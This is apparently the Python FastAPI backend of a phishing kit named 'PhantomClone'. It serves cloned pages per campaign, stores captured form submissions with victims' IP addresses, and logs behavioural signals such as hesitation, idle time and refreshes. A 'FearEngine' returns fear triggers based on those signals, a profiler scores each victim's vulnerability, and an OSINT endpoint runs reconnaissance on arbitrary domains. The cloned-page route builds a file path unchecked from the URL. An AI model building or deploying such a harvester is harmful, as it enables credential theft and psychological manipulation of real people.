from fastapi import FastAPI, Request
from fastapi.staticfiles import StaticFiles
from fastapi.responses import HTMLResponse
from analytics.models import init_db, BehaviorEvent, CapturedSubmission
from server.fear_engine import FearEngine
import json

app = FastAPI(title="PhantomClone Server")
SessionLocal = init_db()
fear_engine = FearEngine()

app.mount("/static", StaticFiles(directory="frontend"), name="static")

@app.post("/capture/{campaign_id}")
async def capture(campaign_id: str, request: Request):
    form_data = await request.form()
    db = SessionLocal()
    db.add(CapturedSubmission(
        campaign_id=campaign_id,
        form_data=json.dumps(dict(form_data)),
        ip_address=request.client.host
    ))
    db.commit()
    db.close()

    return {"status": "logged"}

@app.post("/api/event/{campaign_id}")
async def log_event(campaign_id: str, request: Request):
    body = await request.json()
    db = SessionLocal()
    db.add(BehaviorEvent(
        campaign_id=campaign_id,
        event_type=body.get("type"),
        data=json.dumps(body.get("data", {}))
    ))
    db.commit()
    db.close()
    return {"status": "ok"}

@app.get("/api/fear/{campaign_id}/{signal}")
def get_fear_trigger(campaign_id: str, signal: str):
    return fear_engine.get_trigger(signal)

@app.get("/campaign/{campaign_id}", response_class=HTMLResponse)
def serve_clone(campaign_id: str):
    path = f"campaigns/cloned/{campaign_id}/index.html"
    return open(path).read()

from analytics.profiler import VulnerabilityProfiler
from fastapi.responses import FileResponse

@app.get("/dashboard")
def dashboard():
    return FileResponse("frontend/dashboard.html")

@app.get("/api/report/{campaign_id}")
def get_report(campaign_id: str):
    db = SessionLocal()

    events = db.query(BehaviorEvent).filter_by(campaign_id=campaign_id).all()
    submissions = db.query(CapturedSubmission).filter_by(campaign_id=campaign_id).all()

    hesitations = [
        json.loads(e.data).get("ms", 0)
        for e in events if e.event_type == "field_hesitation"
    ]

    session_data = {
        "avg_field_hesitation_ms": sum(hesitations) / len(hesitations) if hesitations else 0,
        "refresh_count": sum(1 for e in events if e.event_type == "refresh"),
        "wrong_attempts": len(submissions),
        "idle_periods": sum(1 for e in events if e.event_type == "idle"),
        "time_to_submit_s": 60
    }

    profile = VulnerabilityProfiler().generate(session_data)
    db.close()

    return {
        "campaign_id": campaign_id,
        "total_events": len(events),
        "total_submissions": len(submissions),
        "submissions": [
            {"data": json.loads(s.form_data), "ip": s.ip_address, "time": str(s.timestamp)}
            for s in submissions
        ],
        "profile": profile
    }

from osint.recon import OSINTRecon

@app.get("/api/osint/{domain}")
def run_osint(domain: str):
    recon = OSINTRecon(domain)
    return recon.run_all()
